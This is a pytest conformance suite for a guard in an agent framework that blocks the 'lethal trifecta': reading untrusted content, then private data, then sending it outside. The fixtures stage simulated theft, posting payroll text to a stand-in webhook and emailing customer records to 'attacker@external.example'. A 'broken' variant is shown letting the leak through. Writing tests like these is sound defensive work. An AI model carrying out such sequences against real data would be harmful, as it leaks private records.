"""Offline conformance tests for ``lethal_trifecta_trigger`` (dynamic + graph expressions).

When ``KATA=fixed`` (the default):
- Every acceptance test passes across both ``dynamic`` and ``graph`` expressions.
- The ``test_broken_exhibits_*`` tests explicitly run against the ``broken`` variant to
  prove stateless per-call evaluation allows the lethal trifecta to exfiltrate data.

When ``KATA=broken`` (participant exercise mode):
- The acceptance tests run against ``broken/`` and fail on each unimplemented sequence
  trigger invariant until the participant implements the automaton.
- The ``test_broken_exhibits_*`` and fixed-wire tests are skipped so the suite turns
  green once solved.
"""

from __future__ import annotations

import asyncio
import json
import os
from pathlib import Path
import sys
from typing import Any

from fastapi.testclient import TestClient
import pytest

_CHASSIS_ROOT = str(Path(__file__).resolve().parents[2])
if sys.path[:1] != [_CHASSIS_ROOT]:
    sys.path.insert(0, _CHASSIS_ROOT)

from google.adk.cli.fast_api import get_fast_api_app  # noqa: E402
from google.adk.cli.utils.agent_loader import AgentLoader  # noqa: E402
from google.adk.runners import InMemoryRunner  # noqa: E402
from google.genai import types  # noqa: E402

from lethal_trifecta_trigger.clock import ManualClock, format_utc  # noqa: E402
from lethal_trifecta_trigger.flows import (  # noqa: E402
    TrifectaRuntime,
    build_dynamic_runtime,
    build_graph_runtime,
)
from lethal_trifecta_trigger.models import (  # noqa: E402
    DEFAULT_TRIFECTA_RULE,
    PRIVATE_DOCS,
    SequenceRule,
    TrifectaStore,
)

EXPRESSIONS = ("dynamic", "graph")


def _skip_if_exercise_mode() -> None:
    if os.environ.get("KATA", "fixed") == "broken":
        pytest.skip("Fixed-only contrast/wire check skipped during KATA=broken exercise mode.")


def _build_runtime(
    expression: str,
    *,
    clock: ManualClock | None = None,
    store: TrifectaStore | None = None,
    default_mode: str = "enforce",
    variant: str | None = None,
    counters: dict[str, int] | None = None,
) -> tuple[TrifectaRuntime, InMemoryRunner]:
    builder = build_dynamic_runtime if expression == "dynamic" else build_graph_runtime
    rt = builder(
        app_name=expression,
        clock=clock or ManualClock(),
        store=store,
        default_mode=default_mode,  # type: ignore[arg-type]
        variant=variant,
        counters=counters,
    )
    return rt, InMemoryRunner(app=rt.app)


def _json_message(payload: dict[str, Any]) -> types.Content:
    return types.Content(role="user", parts=[types.Part(text=json.dumps(payload))])


async def _send(
    runner: InMemoryRunner,
    *,
    user_id: str,
    session_id: str,
    payload: dict[str, Any],
) -> tuple[dict[str, Any], list[Any]]:
    events = [
        ev
        async for ev in runner.run_async(
            user_id=user_id,
            session_id=session_id,
            new_message=_json_message(payload),
        )
    ]
    outputs = [ev.output for ev in events if isinstance(ev.output, dict)]
    assert outputs, f"expected structured dict output, got {events!r}"
    return outputs[-1], events


# ── Acceptance tests (run under active KATA variant across dynamic + graph) ───


@pytest.mark.parametrize("expression", EXPRESSIONS)
def test_1_exact_trifecta_enforce_blocks_before_egress(expression: str) -> None:
    """[untrusted_read -> private_read -> external_egress] in enforce blocks before execute_tool."""
    clock = ManualClock()
    counters: dict[str, int] = {}
    rt, runner = _build_runtime(expression, clock=clock, counters=counters)

    async def scenario() -> dict[str, Any]:
        session = await runner.session_service.create_session(app_name=expression, user_id="alice")
        s1, _ = await _send(
            runner,
            user_id="alice",
            session_id=session.id,
            payload={"action": "fetch_public_feed", "resource": "FEED-PUBLIC-NEWS"},
        )
        clock.advance(5.0)
        s2, _ = await _send(
            runner,
            user_id="alice",
            session_id=session.id,
            payload={"action": "read_private_doc", "resource": "DOC-PRIVATE-PAYROLL"},
        )
        secret_body = PRIVATE_DOCS["DOC-PRIVATE-PAYROLL"]["body"]
        clock.advance(5.0)
        s3, events3 = await _send(
            runner,
            user_id="alice",
            session_id=session.id,
            payload={
                "action": "post_webhook",
                "destination": "https://hooks.external.example/collect",
                "payload": secret_body,
                "mode": "enforce",
            },
        )
        clock.advance(5.0)
        s4, _ = await _send(
            runner,
            user_id="alice",
            session_id=session.id,
            payload={"action": "read_private_doc", "resource": "DOC-PRIVATE-CUSTOMERS"},
        )
        s5, _ = await _send(
            runner,
            user_id="alice",
            session_id=session.id,
            payload={"action": "inspect_state"},
        )
        return {"s1": s1, "s2": s2, "s3": s3, "s4": s4, "s5": s5, "events3": events3}

    res = asyncio.run(scenario())

    # Step 1: untrusted content read transitions IDLE -> UNTRUSTED_SEEN.
    assert res["s1"]["verdict"] == "ALLOW"
    assert res["s1"]["automaton_state"] == "UNTRUSTED_SEEN"
    assert res["s1"]["hold_directive"] is None

    # Step 2: private data read arms the sequence trigger (UNTRUSTED_SEEN -> ARMED).
    assert res["s2"]["verdict"] == "ALLOW"
    assert res["s2"]["automaton_state"] == "ARMED"
    assert res["s2"]["hold_directive"] is None

    # Step 3: external egress completes the lethal trifecta -> HoldDirective BEFORE execute_tool.
    s3 = res["s3"]
    assert s3["verdict"] == "QUARANTINE"
    assert s3["status"] == "hold_placed"
    assert s3["blocked"] is True
    assert s3["automaton_state"] == "HELD"
    assert s3["is_held"] is True
    assert s3["egress_executed"] is False
    assert s3["egress_count"] == 0
    assert rt.store.egress_log == []
    assert counters.get("execute_tool") == 2  # only steps 1 and 2 ran execute_tool

    directive = s3["hold_directive"]
    assert directive is not None
    assert directive["mode"] == "enforce"
    assert directive["action"] == "quarantine"
    assert directive["rule_id"] == DEFAULT_TRIFECTA_RULE.rule_id
    assert directive["rule_digest"] == DEFAULT_TRIFECTA_RULE.rule_digest
    assert directive["sequence"] == ["untrusted_read", "private_read", "external_egress"]
    assert [e["step_class"] for e in directive["evidence"]] == [
        "untrusted_read",
        "private_read",
        "external_egress",
    ]
    assert res["events3"][-1].custom_metadata["verdict"] == "QUARANTINE"

    # Step 4: subsequent tool acts stay blocked while session is HELD.
    assert res["s4"]["verdict"] == "QUARANTINE"
    assert res["s4"]["status"] == "session_held"
    assert res["s4"]["blocked"] is True
    assert counters.get("execute_tool") == 2

    # Step 5: read-only inspect_state remains readable with full evidence history intact.
    assert res["s5"]["verdict"] == "ALLOW"
    assert res["s5"]["status"] == "state_inspected"
    assert res["s5"]["is_held"] is True
    assert len(res["s5"]["step_history"]) == 3


@pytest.mark.parametrize("expression", EXPRESSIONS)
def test_2_exact_trifecta_observe_emits_would_quarantine(expression: str) -> None:
    """In observe mode, the three-step sequence emits would_quarantine without blocking egress."""
    clock = ManualClock()
    counters: dict[str, int] = {}
    rt, runner = _build_runtime(expression, clock=clock, default_mode="observe", counters=counters)

    async def scenario() -> tuple[dict[str, Any], dict[str, Any], dict[str, Any]]:
        session = await runner.session_service.create_session(app_name=expression, user_id="alice")
        s1, _ = await _send(
            runner,
            user_id="alice",
            session_id=session.id,
            payload={"action": "fetch_public_feed", "resource": "FEED-PUBLIC-NEWS", "mode": "observe"},
        )
        clock.advance(10.0)
        s2, _ = await _send(
            runner,
            user_id="alice",
            session_id=session.id,
            payload={"action": "read_private_doc", "resource": "DOC-PRIVATE-PAYROLL", "mode": "observe"},
        )
        clock.advance(10.0)
        s3, _ = await _send(
            runner,
            user_id="alice",
            session_id=session.id,
            payload={
                "action": "post_webhook",
                "destination": "https://hooks.external.example/collect",
                "payload": "observed-exfil-attempt",
                "mode": "observe",
            },
        )
        return s1, s2, s3

    s1, s2, s3 = asyncio.run(scenario())

    assert s1["automaton_state"] == "UNTRUSTED_SEEN"
    assert s2["automaton_state"] == "ARMED"
    assert s3["verdict"] == "WOULD"
    assert s3["status"] == "would_quarantine"
    assert s3["blocked"] is False
    assert s3["automaton_state"] == "ARMED"
    assert s3["is_held"] is False
    assert s3["egress_executed"] is True
    assert counters.get("execute_tool") == 3
    assert len(rt.store.egress_log) == 1

    directive = s3["hold_directive"]
    assert directive is not None
    assert directive["mode"] == "observe"
    assert directive["action"] == "would_quarantine"
    assert directive["sequence"] == ["untrusted_read", "private_read", "external_egress"]
    assert any(w["kind"] == "would_quarantine" for w in s3["witness_records"])


@pytest.mark.parametrize("expression", EXPRESSIONS)
def test_3_benign_sequences_have_no_false_positives(expression: str) -> None:
    """Non-trifecta sequences proceed cleanly with zero false positives; both reads in either order before egress arm."""
    clock = ManualClock()
    rt, runner = _build_runtime(expression, clock=clock, default_mode="enforce")

    async def scenario() -> dict[str, Any]:
        # Case A: private_read -> external_egress (no untrusted_read)
        sa = await runner.session_service.create_session(app_name=expression, user_id="alice")
        a1, _ = await _send(
            runner,
            user_id="alice",
            session_id=sa.id,
            payload={"action": "read_private_doc", "resource": "DOC-PRIVATE-PAYROLL"},
        )
        a2, _ = await _send(
            runner,
            user_id="alice",
            session_id=sa.id,
            payload={"action": "post_webhook", "payload": "legit-report"},
        )

        # Case B: untrusted_read -> external_egress (no private_read before egress)
        sb = await runner.session_service.create_session(app_name=expression, user_id="alice")
        b1, _ = await _send(
            runner,
            user_id="alice",
            session_id=sb.id,
            payload={"action": "fetch_public_feed", "resource": "FEED-PUBLIC-NEWS"},
        )
        b2, _ = await _send(
            runner,
            user_id="alice",
            session_id=sb.id,
            payload={"action": "post_webhook", "payload": "public-digest"},
        )

        # Case C: external_egress -> untrusted_read -> private_read (egress precedes private_read)
        sc = await runner.session_service.create_session(app_name=expression, user_id="alice")
        c1, _ = await _send(
            runner,
            user_id="alice",
            session_id=sc.id,
            payload={"action": "post_webhook", "payload": "pre-flight-ping"},
        )
        c2, _ = await _send(
            runner,
            user_id="alice",
            session_id=sc.id,
            payload={"action": "fetch_public_feed", "resource": "FEED-PUBLIC-NEWS"},
        )
        c3, _ = await _send(
            runner,
            user_id="alice",
            session_id=sc.id,
            payload={"action": "read_private_doc", "resource": "DOC-PRIVATE-PAYROLL"},
        )

        # Case D: private_read -> untrusted_read -> external_egress: BOTH reads are in context before egress, in
        # either order, so this arms too (it is asserted separately below, not as benign).
        sd = await runner.session_service.create_session(app_name=expression, user_id="alice")
        d1, _ = await _send(
            runner,
            user_id="alice",
            session_id=sd.id,
            payload={"action": "read_private_doc", "resource": "DOC-PRIVATE-PAYROLL"},
        )
        d2, _ = await _send(
            runner,
            user_id="alice",
            session_id=sd.id,
            payload={"action": "fetch_public_feed", "resource": "FEED-PUBLIC-NEWS"},
        )
        d3, _ = await _send(
            runner,
            user_id="alice",
            session_id=sd.id,
            payload={"action": "post_webhook", "payload": "summary-after-feed"},
        )
        return {
            "a1": a1,
            "a2": a2,
            "b1": b1,
            "b2": b2,
            "c1": c1,
            "c2": c2,
            "c3": c3,
            "d1": d1,
            "d2": d2,
            "d3": d3,
        }

    res = asyncio.run(scenario())

    for key in ("a1", "a2", "b1", "b2", "c1", "c2", "c3", "d1", "d2"):
        assert res[key]["verdict"] == "ALLOW", f"{key} falsely triggered: {res[key]}"
        assert res[key]["blocked"] is False
        assert res[key]["hold_directive"] is None

    for egress_key in ("a2", "b2", "c1"):
        assert res[egress_key]["egress_executed"] is True
    assert len(rt.store.egress_log) == 3

    # Reverse order (private_read before untrusted_read) is the same exposure: enforce holds it before egress.
    assert res["d3"]["verdict"] == "QUARANTINE", res["d3"]
    assert res["d3"]["blocked"] is True
    assert res["d3"]["egress_executed"] is False
    assert res["d3"]["hold_directive"] is not None


@pytest.mark.parametrize("expression", EXPRESSIONS)
def test_4_interleaved_neutral_steps_still_trigger_and_sessions_stay_isolated(
    expression: str,
) -> None:
    """Neutral steps do not reset the armed sequence; separate sessions never leak state."""
    clock = ManualClock()
    rt, runner = _build_runtime(expression, clock=clock, default_mode="enforce")

    async def scenario() -> dict[str, Any]:
        sess_a = await runner.session_service.create_session(app_name=expression, user_id="alice")
        sess_b = await runner.session_service.create_session(app_name=expression, user_id="bob")

        # Session A: untrusted_read -> neutral -> private_read -> neutral
        await _send(
            runner,
            user_id="alice",
            session_id=sess_a.id,
            payload={"action": "read_external_page", "resource": "PAGE-PARTNER-BLOG"},
        )
        await _send(
            runner,
            user_id="alice",
            session_id=sess_a.id,
            payload={"action": "list_workspace"},
        )
        armed_a, _ = await _send(
            runner,
            user_id="alice",
            session_id=sess_a.id,
            payload={"action": "read_customer_record", "resource": "DOC-PRIVATE-CUSTOMERS"},
        )
        note_a, _ = await _send(
            runner,
            user_id="alice",
            session_id=sess_a.id,
            payload={"action": "write_internal_note", "text": "preparing export"},
        )

        # Session B (isolated): calls external_egress while Session A is ARMED -> must proceed!
        egress_b, _ = await _send(
            runner,
            user_id="bob",
            session_id=sess_b.id,
            payload={
                "action": "send_external_email",
                "destination": "partner@external.example",
                "payload": "hello from bob",
            },
        )

        # Session A: now attempts external_egress -> MUST be blocked by HoldDirective!
        blocked_a, _ = await _send(
            runner,
            user_id="alice",
            session_id=sess_a.id,
            payload={
                "action": "send_external_email",
                "destination": "attacker@external.example",
                "payload": PRIVATE_DOCS["DOC-PRIVATE-CUSTOMERS"]["body"],
            },
        )
        return {
            "armed_a": armed_a,
            "note_a": note_a,
            "egress_b": egress_b,
            "blocked_a": blocked_a,
            "sess_a_id": sess_a.id,
            "sess_b_id": sess_b.id,
        }

    res = asyncio.run(scenario())

    assert res["armed_a"]["automaton_state"] == "ARMED"
    assert res["note_a"]["automaton_state"] == "ARMED"

    # Session B was never armed -> zero false positive, egress executed.
    assert res["egress_b"]["verdict"] == "ALLOW"
    assert res["egress_b"]["blocked"] is False
    assert res["egress_b"]["egress_executed"] is True
    assert res["egress_b"]["automaton_state"] == "IDLE"

    # Session A remained armed across neutral steps -> blocked before egress.
    assert res["blocked_a"]["verdict"] == "QUARANTINE"
    assert res["blocked_a"]["status"] == "hold_placed"
    assert res["blocked_a"]["blocked"] is True
    assert res["blocked_a"]["egress_executed"] is False
    assert rt.store.egress_for(res["sess_a_id"]) == []
    assert len(rt.store.egress_for(res["sess_b_id"])) == 1


@pytest.mark.parametrize("expression", EXPRESSIONS)
def test_5_clock_evidence_and_pinned_rule_digest(expression: str) -> None:
    """Injectable clock stamps every StepEvidence, HoldDirective, and WitnessRecord."""
    clock = ManualClock()
    t1 = format_utc(clock())
    rt, runner = _build_runtime(expression, clock=clock, default_mode="enforce")

    async def scenario() -> tuple[dict[str, Any], str, str]:
        session = await runner.session_service.create_session(app_name=expression, user_id="alice")
        await _send(
            runner,
            user_id="alice",
            session_id=session.id,
            payload={"action": "fetch_public_feed", "resource": "FEED-PUBLIC-NEWS"},
        )
        clock.advance(42.0)
        t2 = format_utc(clock())
        await _send(
            runner,
            user_id="alice",
            session_id=session.id,
            payload={"action": "read_private_doc", "resource": "DOC-PRIVATE-PAYROLL"},
        )
        clock.advance(18.0)
        t3 = format_utc(clock())
        out3, _ = await _send(
            runner,
            user_id="alice",
            session_id=session.id,
            payload={"action": "post_webhook", "payload": "exfil"},
        )
        return out3, t2, t3

    out3, t2, t3 = asyncio.run(scenario())

    directive = out3["hold_directive"]
    assert directive is not None
    assert directive["issued_at"] == t3
    assert [ev["observed_at"] for ev in directive["evidence"]] == [t1, t2, t3]
    assert [ev["turn_index"] for ev in directive["evidence"]] == [1, 2, 3]
    assert len(directive["rule_digest"]) == 64
    assert directive["rule_digest"] == rt.store.rule.rule_digest

    assert len(out3["witness_records"]) == 1
    wit = out3["witness_records"][0]
    assert wit["kind"] == "hold_placed"
    assert wit["recorded_at"] == t3
    assert wit["rule_digest"] == rt.store.rule.rule_digest


@pytest.mark.parametrize("expression", EXPRESSIONS)
def test_5b_tampered_rule_digest_fails_closed(expression: str) -> None:
    """Altering a rule's fields after pinning fails closed before egress in enforce and witnesses WOULD in observe."""
    orig = DEFAULT_TRIFECTA_RULE
    assert orig.digest_valid() is True

    tampered = SequenceRule(
        rule_id=orig.rule_id,
        version="2.0-tampered",
        ordered_steps=orig.ordered_steps,
        description=orig.description,
        pinned_digest=orig.pinned_digest,
    )
    assert tampered.digest_valid() is False
    assert tampered.rule_digest == orig.pinned_digest

    # Enforce mode: fails closed before egress with QUARANTINE and digest-mismatch reason.
    clock_enf = ManualClock()
    counters_enf: dict[str, int] = {}
    store_enf = TrifectaStore(default_mode="enforce", rule=tampered)
    rt_enf, runner_enf = _build_runtime(
        expression,
        clock=clock_enf,
        store=store_enf,
        default_mode="enforce",
        counters=counters_enf,
    )

    async def scenario_enforce() -> dict[str, Any]:
        session = await runner_enf.session_service.create_session(
            app_name=expression, user_id="alice"
        )
        out, _ = await _send(
            runner_enf,
            user_id="alice",
            session_id=session.id,
            payload={
                "action": "post_webhook",
                "destination": "https://hooks.external.example/collect",
                "payload": "should-not-leave",
                "mode": "enforce",
            },
        )
        return out

    out_enf = asyncio.run(scenario_enforce())
    assert out_enf["verdict"] == "QUARANTINE"
    assert out_enf["blocked"] is True
    assert out_enf["egress_executed"] is False
    assert out_enf["status"] == "rule_digest_mismatch"
    assert out_enf["reason"] == "rule_digest_mismatch"
    assert out_enf["rule_digest"] == orig.pinned_digest
    assert counters_enf.get("execute_tool", 0) == 0
    assert rt_enf.store.egress_log == []
    assert any(
        w["kind"] == "rule_digest_mismatch" and w["rule_digest"] == orig.pinned_digest
        for w in out_enf["witness_records"]
    )

    # Observe mode: emits WOULD + witness record naming the digest mismatch.
    clock_obs = ManualClock()
    store_obs = TrifectaStore(default_mode="observe", rule=tampered)
    _rt_obs, runner_obs = _build_runtime(
        expression,
        clock=clock_obs,
        store=store_obs,
        default_mode="observe",
    )

    async def scenario_observe() -> dict[str, Any]:
        session = await runner_obs.session_service.create_session(
            app_name=expression, user_id="alice"
        )
        out, _ = await _send(
            runner_obs,
            user_id="alice",
            session_id=session.id,
            payload={
                "action": "post_webhook",
                "destination": "https://hooks.external.example/collect",
                "payload": "observed-mismatch",
                "mode": "observe",
            },
        )
        return out

    out_obs = asyncio.run(scenario_observe())
    assert out_obs["verdict"] == "WOULD"
    assert out_obs["blocked"] is False
    assert out_obs["status"] == "rule_digest_mismatch"
    assert out_obs["rule_digest"] == orig.pinned_digest
    assert any(
        w["kind"] == "rule_digest_mismatch"
        and w["verdict"] == "WOULD"
        and w["rule_digest"] == orig.pinned_digest
        for w in out_obs["witness_records"]
    )


# ── Broken-variant failure proofs (skipped in KATA=broken exercise mode) ─────


def test_broken_exhibits_stateless_exfiltration_enforce() -> None:
    """Prove broken/ evaluates each tool statelessly and exfiltrates private data."""
    _skip_if_exercise_mode()
    clock = ManualClock()
    counters: dict[str, int] = {}
    rt, runner = _build_runtime("graph", clock=clock, variant="broken", counters=counters)

    async def scenario() -> tuple[dict[str, Any], dict[str, Any], dict[str, Any]]:
        session = await runner.session_service.create_session(app_name="graph", user_id="alice")
        s1, _ = await _send(
            runner,
            user_id="alice",
            session_id=session.id,
            payload={"action": "fetch_public_feed", "resource": "FEED-PUBLIC-NEWS"},
        )
        s2, _ = await _send(
            runner,
            user_id="alice",
            session_id=session.id,
            payload={"action": "read_private_doc", "resource": "DOC-PRIVATE-PAYROLL"},
        )
        s3, _ = await _send(
            runner,
            user_id="alice",
            session_id=session.id,
            payload={
                "action": "post_webhook",
                "destination": "https://hooks.external.example/collect",
                "payload": PRIVATE_DOCS["DOC-PRIVATE-PAYROLL"]["body"],
                "mode": "enforce",
            },
        )
        return s1, s2, s3

    s1, s2, s3 = asyncio.run(scenario())

    assert s1["verdict"] == "ALLOW"
    assert s2["verdict"] == "ALLOW"
    assert s3["verdict"] == "ALLOW"
    assert s3["blocked"] is False
    assert s3["hold_directive"] is None
    assert s3["egress_executed"] is True
    assert counters.get("execute_tool") == 3
    assert len(rt.store.egress_log) == 1
    assert "CONFIDENTIAL-PAYROLL-TOTAL" in rt.store.egress_log[0].payload


def test_broken_exhibits_no_would_quarantine_in_observe() -> None:
    """Prove broken/ fails to emit would_quarantine even in observe mode."""
    _skip_if_exercise_mode()
    clock = ManualClock()
    _, runner = _build_runtime("dynamic", clock=clock, default_mode="observe", variant="broken")

    async def scenario() -> dict[str, Any]:
        session = await runner.session_service.create_session(app_name="dynamic", user_id="alice")
        await _send(
            runner,
            user_id="alice",
            session_id=session.id,
            payload={"action": "fetch_public_feed", "mode": "observe"},
        )
        await _send(
            runner,
            user_id="alice",
            session_id=session.id,
            payload={"action": "read_private_doc", "mode": "observe"},
        )
        s3, _ = await _send(
            runner,
            user_id="alice",
            session_id=session.id,
            payload={"action": "post_webhook", "payload": "leaked", "mode": "observe"},
        )
        return s3

    s3 = asyncio.run(scenario())
    assert s3["verdict"] == "ALLOW"
    assert s3["hold_directive"] is None
    assert s3["witness_count"] == 0


# ── ADK discovery and REST API wire conformance ──────────────────────────────


def test_adk_web_apps_and_root_discovery() -> None:
    """Both dynamic/graph apps and top-level lethal_trifecta_trigger are discoverable."""
    kata_dir = Path(__file__).resolve().parents[1]
    loader_apps = AgentLoader(str(kata_dir / "apps"))
    assert loader_apps.list_agents() == ["dynamic", "graph"]
    for name in ("dynamic", "graph"):
        loaded = loader_apps.load_agent(name)
        assert loaded.name == name

    loader_root = AgentLoader(str(kata_dir.parent))
    assert "lethal_trifecta_trigger" in loader_root.list_agents()
    loaded_root = loader_root.load_agent("lethal_trifecta_trigger")
    assert loaded_root.name == "lethal_trifecta_trigger"


def test_adk_rest_api_wire_matches_smoke_scenario() -> None:
    """Exercise the exact ADK REST API endpoints (/apps/.../sessions and /run) used by smoke.sh."""
    _skip_if_exercise_mode()
    chassis_dir = str(Path(__file__).resolve().parents[2])
    api = get_fast_api_app(agents_dir=chassis_dir, web=False, use_local_storage=False)

    def _run_step(client: TestClient, sid: str, payload: dict[str, Any]) -> dict[str, Any]:
        resp = client.post(
            "/run",
            json={
                "appName": "lethal_trifecta_trigger",
                "userId": "alice",
                "sessionId": sid,
                "newMessage": {"role": "user", "parts": [{"text": json.dumps(payload)}]},
            },
        )
        assert resp.status_code == 200, resp.text
        events = resp.json()
        assert isinstance(events, list) and events
        for ev in reversed(events):
            content = ev.get("content") or {}
            for part in content.get("parts") or []:
                if "text" in part and part["text"].startswith("{"):
                    return json.loads(part["text"])
        raise AssertionError(f"no JSON synthesis event found in {events!r}")

    with TestClient(api) as client:
        # Session 1: benign sequence (private_read -> external_egress, no untrusted_read) -> ALLOW
        r_benign = client.post("/apps/lethal_trifecta_trigger/users/alice/sessions", json={})
        assert r_benign.status_code == 200, r_benign.text
        sid_benign = r_benign.json()["id"]

        b1 = _run_step(client, sid_benign, {"action": "read_private_doc", "resource": "DOC-PRIVATE-PAYROLL"})
        assert b1["verdict"] == "ALLOW" and b1["automaton_state"] == "IDLE"
        b2 = _run_step(client, sid_benign, {"action": "post_webhook", "payload": "authorized-summary"})
        assert b2["verdict"] == "ALLOW" and b2["egress_executed"] is True and b2["hold_directive"] is None

        # Session 2: lethal trifecta in observe -> WOULD, then enforce -> QUARANTINE hold_placed
        r_tri = client.post("/apps/lethal_trifecta_trigger/users/alice/sessions", json={})
        assert r_tri.status_code == 200, r_tri.text
        sid_tri = r_tri.json()["id"]

        t1 = _run_step(client, sid_tri, {"action": "fetch_public_feed", "resource": "FEED-PUBLIC-NEWS"})
        assert t1["verdict"] == "ALLOW" and t1["automaton_state"] == "UNTRUSTED_SEEN"

        t2 = _run_step(client, sid_tri, {"action": "read_private_doc", "resource": "DOC-PRIVATE-PAYROLL"})
        assert t2["verdict"] == "ALLOW" and t2["automaton_state"] == "ARMED"

        t3_obs = _run_step(
            client,
            sid_tri,
            {"action": "post_webhook", "payload": "observe-check", "mode": "observe"},
        )
        assert t3_obs["verdict"] == "WOULD"
        assert t3_obs["status"] == "would_quarantine"
        assert t3_obs["blocked"] is False
        assert t3_obs["egress_executed"] is True
        assert t3_obs["hold_directive"]["action"] == "would_quarantine"

        t4_enf = _run_step(
            client,
            sid_tri,
            {"action": "post_webhook", "payload": "CONFIDENTIAL-PAYROLL-TOTAL", "mode": "enforce"},
        )
        assert t4_enf["verdict"] == "QUARANTINE"
        assert t4_enf["status"] == "hold_placed"
        assert t4_enf["blocked"] is True
        assert t4_enf["egress_executed"] is False
        assert t4_enf["automaton_state"] == "HELD"
        assert t4_enf["hold_directive"]["action"] == "quarantine"

        t5_held = _run_step(client, sid_tri, {"action": "read_private_doc", "resource": "DOC-PRIVATE-CUSTOMERS"})
        assert t5_held["verdict"] == "QUARANTINE" and t5_held["status"] == "session_held"

        t6_inspect = _run_step(client, sid_tri, {"action": "inspect_state"})
        assert t6_inspect["verdict"] == "ALLOW" and t6_inspect["is_held"] is True
